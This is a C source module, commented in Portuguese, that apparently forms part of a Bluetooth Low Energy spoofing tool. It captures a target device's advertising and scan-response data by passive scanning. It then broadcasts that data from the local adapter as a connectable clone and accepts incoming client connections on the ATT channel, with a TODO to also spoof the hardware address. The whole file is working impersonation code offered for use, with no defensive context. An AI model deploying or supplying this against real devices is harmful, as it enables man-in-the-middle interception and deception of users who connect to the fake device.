#include "anuncio.h"
#include <bluetooth/bluetooth.h>
#include <bluetooth/hci.h>
#include <bluetooth/hci_lib.h>
#include <bluetooth/l2cap.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <string.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>
#include <time.h>

/* abre socket HCI raw pra mandar comandos direto */
static int hci_abrir(int dev) {
    int fd = hci_open_dev(dev);
    if (fd < 0) {
        fprintf(stderr, R "[!] hci_open_dev(%d): %s\n" RST, dev, strerror(errno));
        return -1;
    }
    return fd;
}

int anuncio_capturar(int hci_dev, const uint8_t addr[6],
                     uint8_t *adv_data, int *adv_len,
                     uint8_t *scan_rsp, int *scan_rsp_len,
                     int timeout_s) {
    int fd = hci_abrir(hci_dev);
    if (fd < 0) return -1;

    /* ativa scan LE passivo */
    struct hci_filter flt;
    hci_filter_clear(&flt);
    hci_filter_set_ptype(HCI_EVENT_PKT, &flt);
    hci_filter_set_event(EVT_LE_META_EVENT, &flt);
    setsockopt(fd, SOL_HCI, HCI_FILTER, &flt, sizeof(flt));

    uint8_t scan_params[7] = {
        0x01,       /* LE scan type: passivo */
        0x10, 0x00, /* interval: 16 * 0.625ms = 10ms */
        0x10, 0x00, /* window */
        0x00,       /* own address: public */
        0x00        /* filter policy: aceita tudo */
    };
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_SCAN_PARAMETERS,
                 sizeof(scan_params), scan_params);

    uint8_t scan_enable[2] = { 0x01, 0x00 };
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_SCAN_ENABLE,
                 sizeof(scan_enable), scan_enable);

    printf("[*] escaneando por %s...\n", bt_ntoa((const bdaddr_t *)addr, NULL));

    *adv_len       = 0;
    *scan_rsp_len  = 0;
    int encontrou  = 0;

    time_t inicio = time(NULL);
    uint8_t buf[HCI_MAX_EVENT_SIZE];

    while (!encontrou && (int)(time(NULL) - inicio) < timeout_s) {
        struct timeval tv = { .tv_sec = 1, .tv_usec = 0 };
        fd_set fds;
        FD_ZERO(&fds); FD_SET(fd, &fds);
        if (select(fd + 1, &fds, NULL, NULL, &tv) <= 0) continue;

        int r = read(fd, buf, sizeof(buf));
        if (r < 3) continue;

        /* HCI event: type=0x04, code=0x3E (LE Meta), subcode=0x02 (LE Advertising Report) */
        if (buf[0] != HCI_EVENT_PKT || buf[1] != EVT_LE_META_EVENT) continue;
        if (buf[3] != 0x02) continue;  /* nao e advertising report */

        int num_reports = buf[4];
        uint8_t *p = buf + 5;

        for (int i = 0; i < num_reports; i++) {
            uint8_t evt_type = p[0];
            /* p[1] = address type, p[2..7] = address (little-endian) */
            uint8_t *raddr = p + 2;

            /* compara com o alvo (addr esta em big-endian, BLE em little) */
            int match = 1;
            for (int j = 0; j < 6; j++) {
                if (raddr[j] != addr[5 - j]) { match = 0; break; }
            }

            if (match) {
                int data_len = p[8];
                if (evt_type == 0x00 || evt_type == 0x01 || evt_type == 0x02) {
                    /* ADV_IND, ADV_DIRECT_IND, ADV_NONCONN_IND */
                    if (data_len > 0 && data_len <= 31) {
                        memcpy(adv_data, p + 9, data_len);
                        *adv_len = data_len;
                    }
                } else if (evt_type == 0x04) {
                    /* SCAN_RSP */
                    if (data_len > 0 && data_len <= 31) {
                        memcpy(scan_rsp, p + 9, data_len);
                        *scan_rsp_len = data_len;
                    }
                }

                /* considera completo se capturou adv_data (scan_rsp e opcional) */
                if (*adv_len > 0) {
                    printf(G "[+] adv_data capturado (%d bytes)\n" RST, *adv_len);
                    encontrou = 1;
                }
            }

            /* avanca pro proximo report */
            p += 9 + p[8] + 1;  /* +1 pra o RSSI no final */
        }
    }

    /* desativa scan */
    scan_enable[0] = 0x00;
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_SCAN_ENABLE,
                 sizeof(scan_enable), scan_enable);
    hci_close_dev(fd);

    return encontrou ? 0 : -1;
}

int anuncio_iniciar(int hci_dev,
                    const uint8_t *adv_data, int adv_len,
                    const uint8_t *scan_rsp, int scan_rsp_len,
                    const uint8_t addr_clone[6]) {
    int fd = hci_abrir(hci_dev);
    if (fd < 0) return -1;

    /* configura parametros de advertising */
    le_set_advertising_parameters_cp adv_params = {0};
    adv_params.min_interval = htobs(0x00A0);  /* 100ms */
    adv_params.max_interval = htobs(0x00A0);
    adv_params.advtype       = 0x00;  /* ADV_IND - connectable undirected */
    adv_params.own_bdaddr_type = 0x00;
    adv_params.chan_map      = 0x07;  /* canais 37, 38, 39 */

    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_ADVERTISING_PARAMETERS,
                 LE_SET_ADVERTISING_PARAMETERS_CP_SIZE, &adv_params);

    /* seta advertising data */
    le_set_advertising_data_cp adv_cp = {0};
    adv_cp.length = (uint8_t)adv_len;
    if (adv_len > 0) memcpy(adv_cp.data, adv_data, adv_len);
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_ADVERTISING_DATA,
                 LE_SET_ADVERTISING_DATA_CP_SIZE, &adv_cp);

    /* seta scan response se tiver */
    if (scan_rsp_len > 0) {
        le_set_scan_response_data_cp srsp = {0};
        srsp.length = (uint8_t)scan_rsp_len;
        memcpy(srsp.data, scan_rsp, scan_rsp_len);
        hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_SCAN_RESPONSE_DATA,
                     LE_SET_SCAN_RESPONSE_DATA_CP_SIZE, &srsp);
    }

    /* ativa advertising */
    le_set_advertise_enable_cp en = { .enable = 1 };
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_ADVERTISE_ENABLE,
                 LE_SET_ADVERTISE_ENABLE_CP_SIZE, &en);

    printf(G "[+] anunciando como clone em hci%d\n" RST, hci_dev);
    (void)addr_clone;  /* TODO: spoofar BD_ADDR se o firmware suportar */

    hci_close_dev(fd);
    return 0;
}

int anuncio_parar(int hci_dev) {
    int fd = hci_abrir(hci_dev);
    if (fd < 0) return -1;
    le_set_advertise_enable_cp en = { .enable = 0 };
    hci_send_cmd(fd, OGF_LE_CTL, OCF_LE_SET_ADVERTISE_ENABLE,
                 LE_SET_ADVERTISE_ENABLE_CP_SIZE, &en);
    hci_close_dev(fd);
    return 0;
}

int anuncio_aguardar_conexao(int hci_dev, int timeout_s) {
    /* cria socket L2CAP ATT e aguarda conexao de entrada */
    int fd = socket(AF_BLUETOOTH, SOCK_SEQPACKET, BTPROTO_L2CAP);
    if (fd < 0) { perror("socket"); return -1; }

    struct sockaddr_l2 addr = {0};
    addr.l2_family      = AF_BLUETOOTH;
    addr.l2_bdaddr_type = BDADDR_LE_PUBLIC;
    addr.l2_cid         = htobs(ATT_CID);
    bacpy(&addr.l2_bdaddr, BDADDR_ANY);

    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("bind"); close(fd); return -1;
    }

    listen(fd, 1);

    struct timeval tv = { .tv_sec = timeout_s };
    fd_set fds;
    FD_ZERO(&fds); FD_SET(fd, &fds);

    printf("[*] aguardando conexao do cliente...\n");
    if (select(fd + 1, &fds, NULL, NULL, &tv) <= 0) {
        close(fd);
        return -1;
    }

    struct sockaddr_l2 cli = {0};
    socklen_t cli_len = sizeof(cli);
    int client_fd = accept(fd, (struct sockaddr *)&cli, &cli_len);
    close(fd);  /* fecha o listening socket */

    if (client_fd < 0) { perror("accept"); return -1; }

    char addr_str[18];
    ba2str(&cli.l2_bdaddr, addr_str);
    printf(G "[+] cliente conectado: %s\n" RST, addr_str);

    return client_fd;
    (void)hci_dev;
}
